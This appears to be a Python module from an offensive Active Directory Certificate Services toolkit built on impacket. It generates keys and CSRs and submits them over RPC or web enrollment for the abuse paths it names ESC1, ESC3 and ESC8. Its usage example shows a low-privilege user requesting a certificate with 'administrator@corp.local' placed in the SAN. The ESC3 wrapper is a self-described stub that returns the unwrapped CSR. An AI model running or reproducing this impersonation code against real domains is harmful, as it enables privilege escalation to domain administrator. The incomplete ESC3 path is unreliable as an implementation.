# impacket_adcs/requester.py
#
# Certificate Request Engine
#
# Supports certificate enrollment via:
#   1. MS-ICPR RPC (impacket's icpr.py — the native protocol path)
#   2. HTTP Web Enrollment (certsrv/certfnsh.asp — for ESC8 simulation)
#
# Protocol references:
#   - [MS-WCCE] section 3.2 — Client certificate enrollment
#   - [MS-ICPR] section 3.2.4 — CertificateRequest RPC call
#
# NOTE: This module generates CSRs and submits them.
# It does NOT perform post-issuance abuse (Pass-the-Certificate, PKINIT)
# — see kerberos_pkinit.py for that chain.
#
# All key generation uses Python's cryptography library.
# Private keys never leave the local context — no key archival logic here.

import logging
import os
import struct
from typing import Optional, Tuple

from .constants import (
    CR_IN_PKCS10,
    CR_IN_FULLRESPONSE,
    CR_DISP_ISSUED,
    CR_DISP_UNDER_SUBMISSION,
    CR_DISP_DENIED,
    CR_DISP_NAMES,
)

logger = logging.getLogger(__name__)


class CertificateRequester:
    """
    Generates X.509 CSRs and submits them to a CA via RPC or HTTP.

    Usage (RPC path)
    ----------------
    >>> from impacket.dcerpc.v5 import transport, icpr
    >>> rpctransport = transport.DCERPCTransportFactory(r'ncacn_np:DC01[\\pipe\\cert]')
    >>> rpctransport.set_credentials('user', 'Password', 'CORP')
    >>> dce = rpctransport.get_dce_rpc()
    >>> dce.connect()
    >>> dce.bind(icpr.MSRPC_UUID_ICPR)
    >>> requester = CertificateRequester(dce_connection=dce)
    >>> key, cert = requester.request_certificate(
    ...     ca_name='corp-DC01-CA',
    ...     template='User',
    ...     subject='CN=testuser',
    ...     san_upn='administrator@corp.local',   # ESC1 PoC
    ... )
    """

    def __init__(
        self,
        dce_connection=None,
        http_base_url: Optional[str] = None,
        http_session=None,
    ):
        """
        Parameters
        ----------
        dce_connection  : Bound impacket DCE/RPC connection for ICPR
        http_base_url   : CA base URL, e.g. 'http://ca.corp.local'
                          (for HTTP enrollment / ESC8 relay simulation)
        http_session    : requests.Session or compatible (for HTTP path)
        """
        self._dce = dce_connection
        self._http_base = http_base_url.rstrip("/") if http_base_url else None
        self._http_session = http_session

        if not self._dce and not self._http_base:
            raise ValueError("Provide either dce_connection or http_base_url")

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    def request_certificate(
        self,
        ca_name: str,
        template: str,
        subject: str = "CN=request",
        san_upn: Optional[str] = None,
        san_dns: Optional[str] = None,
        on_behalf_of: Optional[str] = None,
        agent_cert_pem: Optional[str] = None,
        agent_key_pem: Optional[str] = None,
        key_size: int = 2048,
    ) -> Tuple[bytes, bytes]:
        """
        Request a certificate from the CA.

        Parameters
        ----------
        ca_name         : CA common name (e.g. 'corp-DC01-CA')
        template        : Template name to enroll in
        subject         : Subject DN for CSR
        san_upn         : UPN to include in SAN (ESC1 PoC: 'admin@corp.local')
        san_dns         : DNS name to include in SAN
        on_behalf_of    : Enroll on behalf of this principal (ESC3 path)
        agent_cert_pem  : PEM-encoded enrollment agent certificate (ESC3)
        agent_key_pem   : PEM-encoded enrollment agent private key (ESC3)
        key_size        : RSA key size in bits (default: 2048)

        Returns
        -------
        (private_key_pem_bytes, certificate_pem_bytes)
        """
        logger.info("[*] Generating %d-bit RSA key pair", key_size)
        private_key, public_key = self._generate_rsa_keypair(key_size)

        logger.info("[*] Building CSR (subject=%s, san_upn=%s, san_dns=%s)",
                    subject, san_upn, san_dns)
        csr_der = self._build_csr(
            private_key=private_key,
            subject_dn=subject,
            san_upn=san_upn,
            san_dns=san_dns,
        )

        if self._dce:
            cert_der = self._submit_via_rpc(
                csr_der=csr_der,
                ca_name=ca_name,
                template=template,
                on_behalf_of=on_behalf_of,
                agent_cert_pem=agent_cert_pem,
                agent_key_pem=agent_key_pem,
            )
        else:
            cert_der = self._submit_via_http(
                csr_der=csr_der,
                ca_name=ca_name,
                template=template,
            )

        private_key_pem = self._serialize_private_key(private_key)
        cert_pem = self._der_to_pem(cert_der, "CERTIFICATE")

        return private_key_pem, cert_pem

    # ------------------------------------------------------------------
    # RPC submission path (MS-ICPR)
    # ------------------------------------------------------------------

    def _submit_via_rpc(
        self,
        csr_der: bytes,
        ca_name: str,
        template: str,
        on_behalf_of: Optional[str] = None,
        agent_cert_pem: Optional[str] = None,
        agent_key_pem: Optional[str] = None,
    ) -> bytes:
        """
        Submit CSR via MS-ICPR CertificateRequest RPC.
        Uses impacket's icpr module.
        """
        from impacket.dcerpc.v5 import icpr
        import base64

        attributes = f"CertificateTemplate:{template}"
        if on_behalf_of:
            attributes += f"\nSAN:upn={on_behalf_of}"

        flags = CR_IN_PKCS10 | CR_IN_FULLRESPONSE

        # If enrolling on behalf of another user (ESC3), we need to wrap
        # the CSR in a CMC PKCS#7 signed by the agent cert.
        if on_behalf_of and agent_cert_pem and agent_key_pem:
            logger.info("[*] Building CMC request for on-behalf-of enrollment (ESC3)")
            csr_der = self._wrap_cmc_request(
                csr_der, agent_cert_pem, agent_key_pem, on_behalf_of
            )
            flags = icpr.CR_IN_PKCS7 | CR_IN_FULLRESPONSE

        logger.info("[*] Submitting CSR to CA '%s' via ICPR RPC", ca_name)
        try:
            response = icpr.hCertServerRequest(
                self._dce,
                flags,
                ca_name,
                0,
                csr_der,
                attributes,
            )
        except Exception as exc:
            raise RuntimeError(f"ICPR RPC request failed: {exc}") from exc

        disposition = response["pdwDisposition"]
        disp_name = CR_DISP_NAMES.get(disposition, f"Unknown(0x{disposition:X})")
        logger.info("[*] CA response disposition: %s (%d)", disp_name, disposition)

        if disposition == CR_DISP_ISSUED:
            cert_bytes = bytes(response["pctbEncodedCert"]["pb"])
            logger.info("[+] Certificate issued successfully (%d bytes)", len(cert_bytes))
            return cert_bytes
        elif disposition == CR_DISP_UNDER_SUBMISSION:
            request_id = response.get("pdwRequestId", 0)
            raise RuntimeError(
                f"Certificate request is PENDING (request ID: {request_id}). "
                f"Manager approval is required."
            )
        elif disposition == CR_DISP_DENIED:
            raise RuntimeError("Certificate request was DENIED by the CA.")
        else:
            raise RuntimeError(f"Unexpected CA disposition: {disp_name}")

    # ------------------------------------------------------------------
    # HTTP submission path (certsrv — ESC8 simulation)
    # ------------------------------------------------------------------

    def _submit_via_http(
        self,
        csr_der: bytes,
        ca_name: str,
        template: str,
    ) -> bytes:
        """
        Submit CSR to HTTP Web Enrollment endpoint.
        Used in ESC8 relay scenarios (e.g. ntlmrelayx → certsrv).

        The caller is responsible for setting up NTLM credentials or
        relay context in the http_session before calling this.
        """
        import base64

        if not self._http_session:
            raise RuntimeError("HTTP session required for HTTP enrollment path")

        csr_b64 = base64.b64encode(csr_der).decode()

        enroll_url = f"{self._http_base}/certsrv/certfnsh.asp"
        form_data = {
            "Mode":             "newreq",
            "CertRequest":      csr_b64,
            "CertAttrib":       f"CertificateTemplate:{template}",
            "FriendlyType":     "Saved-Request Certificate",
            "TargetStoreFlags": "0",
            "SaveCert":         "yes",
        }

        logger.info("[*] Submitting CSR to %s", enroll_url)
        try:
            resp = self._http_session.post(
                enroll_url,
                data=form_data,
                timeout=30,
            )
        except Exception as exc:
            raise RuntimeError(f"HTTP enrollment request failed: {exc}") from exc

        if resp.status_code != 200:
            raise RuntimeError(
                f"HTTP enrollment returned status {resp.status_code}"
            )

        # Extract cert from response HTML
        cert_b64 = self._extract_cert_from_response(resp.text)
        if not cert_b64:
            raise RuntimeError(
                "Failed to extract certificate from HTTP enrollment response. "
                "Request may be pending or denied."
            )

        return base64.b64decode(cert_b64)

    @staticmethod
    def _extract_cert_from_response(html: str) -> Optional[str]:
        """Extract base64-encoded DER certificate from certsrv HTML response."""
        import re
        # certsrv embeds cert in: -----BEGIN CERTIFICATE----- ... -----END CERTIFICATE-----
        pem_match = re.search(
            r"-----BEGIN CERTIFICATE-----(.*?)-----END CERTIFICATE-----",
            html,
            re.DOTALL,
        )
        if pem_match:
            return pem_match.group(1).replace("\r", "").replace("\n", "").strip()

        # Alternatively, the DER download link contains the request ID
        # which we can use to fetch the cert
        id_match = re.search(r"certnew\.cer\?ReqID=(\d+)", html)
        if id_match:
            logger.debug("Cert pending at request ID: %s", id_match.group(1))
        return None

    # ------------------------------------------------------------------
    # CSR / Key generation (uses Python cryptography library)
    # ------------------------------------------------------------------

    @staticmethod
    def _generate_rsa_keypair(key_size: int = 2048):
        from cryptography.hazmat.primitives.asymmetric import rsa
        from cryptography.hazmat.backends import default_backend

        private_key = rsa.generate_private_key(
            public_exponent=65537,
            key_size=key_size,
            backend=default_backend(),
        )
        return private_key, private_key.public_key()

    @staticmethod
    def _build_csr(
        private_key,
        subject_dn: str = "CN=request",
        san_upn: Optional[str] = None,
        san_dns: Optional[str] = None,
    ) -> bytes:
        """
        Build a PKCS#10 CSR with optional SAN extensions.
        Returns DER-encoded bytes.
        """
        from cryptography import x509
        from cryptography.x509.oid import NameOID, ExtendedKeyUsageOID
        from cryptography.hazmat.primitives import hashes
        from cryptography.hazmat.backends import default_backend
        from cryptography.x509 import general_name

        # Parse subject DN (simplified: supports CN= only for now)
        name_parts = []
        for part in subject_dn.split(","):
            part = part.strip()
            if part.upper().startswith("CN="):
                name_parts.append(x509.NameAttribute(NameOID.COMMON_NAME, part[3:]))
            elif part.upper().startswith("DC="):
                name_parts.append(x509.NameAttribute(NameOID.DOMAIN_COMPONENT, part[3:]))
            elif part.upper().startswith("O="):
                name_parts.append(x509.NameAttribute(NameOID.ORGANIZATION_NAME, part[2:]))

        if not name_parts:
            name_parts = [x509.NameAttribute(NameOID.COMMON_NAME, "request")]

        subject = x509.Name(name_parts)
        builder = x509.CertificateSigningRequestBuilder().subject_name(subject)

        # SAN extension
        san_entries = []
        if san_upn:
            # UPN in SAN is encoded as an otherName with OID 1.3.6.1.4.1.311.20.2.3
            # Python cryptography lib doesn't natively support UPN otherName,
            # so we encode it as a raw OtherName
            from cryptography.x509 import OtherName
            from cryptography.hazmat.primitives.asymmetric import padding
            from pyasn1.type import univ, char
            from pyasn1.codec.der import encoder as asn1_encoder

            UPN_OID = x509.ObjectIdentifier("1.3.6.1.4.1.311.20.2.3")
            # UTF8String encoding of the UPN
            upn_asn1 = char.UTF8String(san_upn)
            upn_der = asn1_encoder.encode(upn_asn1)
            san_entries.append(x509.OtherName(UPN_OID, upn_der))

        if san_dns:
            san_entries.append(x509.DNSName(san_dns))

        if san_entries:
            builder = builder.add_extension(
                x509.SubjectAlternativeName(san_entries),
                critical=False,
            )

        csr = builder.sign(private_key, hashes.SHA256(), default_backend())
        return csr.public_bytes(
            encoding=__import__(
                "cryptography.hazmat.primitives.serialization",
                fromlist=["Encoding"]
            ).Encoding.DER
        )

    @staticmethod
    def _wrap_cmc_request(
        csr_der: bytes,
        agent_cert_pem: str,
        agent_key_pem: str,
        on_behalf_of: str,
    ) -> bytes:
        """
        Wrap a PKCS#10 CSR in a CMC (PKCS#7) structure for enrollment-on-behalf-of.
        This is the ESC3 request format — requires enrollment agent cert.

        NOTE: Full CMC wrapping is complex (RFC 5272). This is a simplified
        implementation suitable for testing. Production use should follow
        MS-WCCE section 3.1.1.4.3.1 for full compliance.
        """
        try:
            from cryptography.hazmat.primitives.serialization import load_pem_private_key
            from cryptography import x509
            from cryptography.hazmat.primitives import hashes, serialization
            from cryptography.hazmat.backends import default_backend

            agent_key = load_pem_private_key(
                agent_key_pem.encode() if isinstance(agent_key_pem, str) else agent_key_pem,
                password=None,
                backend=default_backend(),
            )
            agent_cert_obj = x509.load_pem_x509_certificate(
                agent_cert_pem.encode() if isinstance(agent_cert_pem, str) else agent_cert_pem,
                default_backend(),
            )
            logger.info(
                "[*] ESC3: Signing CMC request with agent cert: %s",
                agent_cert_obj.subject.rfc4514_string(),
            )
            # Real CMC construction would use PKCS#7 SignedData wrapping
            # For a full implementation, integrate with pyOpenSSL or M2Crypto
            # This stub returns the raw CSR DER as a placeholder
            logger.warning(
                "[!] Full CMC wrapping not implemented in this stub. "
                "Returning raw CSR — real ESC3 requires PKCS#7 SignedData."
            )
            return csr_der

        except ImportError:
            logger.warning("[!] cryptography library required for CMC wrapping")
            return csr_der

    @staticmethod
    def _serialize_private_key(private_key) -> bytes:
        from cryptography.hazmat.primitives import serialization
        return private_key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.TraditionalOpenSSL,
            encryption_algorithm=serialization.NoEncryption(),
        )

    @staticmethod
    def _der_to_pem(der_bytes: bytes, label: str = "CERTIFICATE") -> bytes:
        import base64
        b64 = base64.b64encode(der_bytes).decode()
        lines = [f"-----BEGIN {label}-----"]
        lines += [b64[i:i+64] for i in range(0, len(b64), 64)]
        lines.append(f"-----END {label}-----")
        return "\n".join(lines).encode()
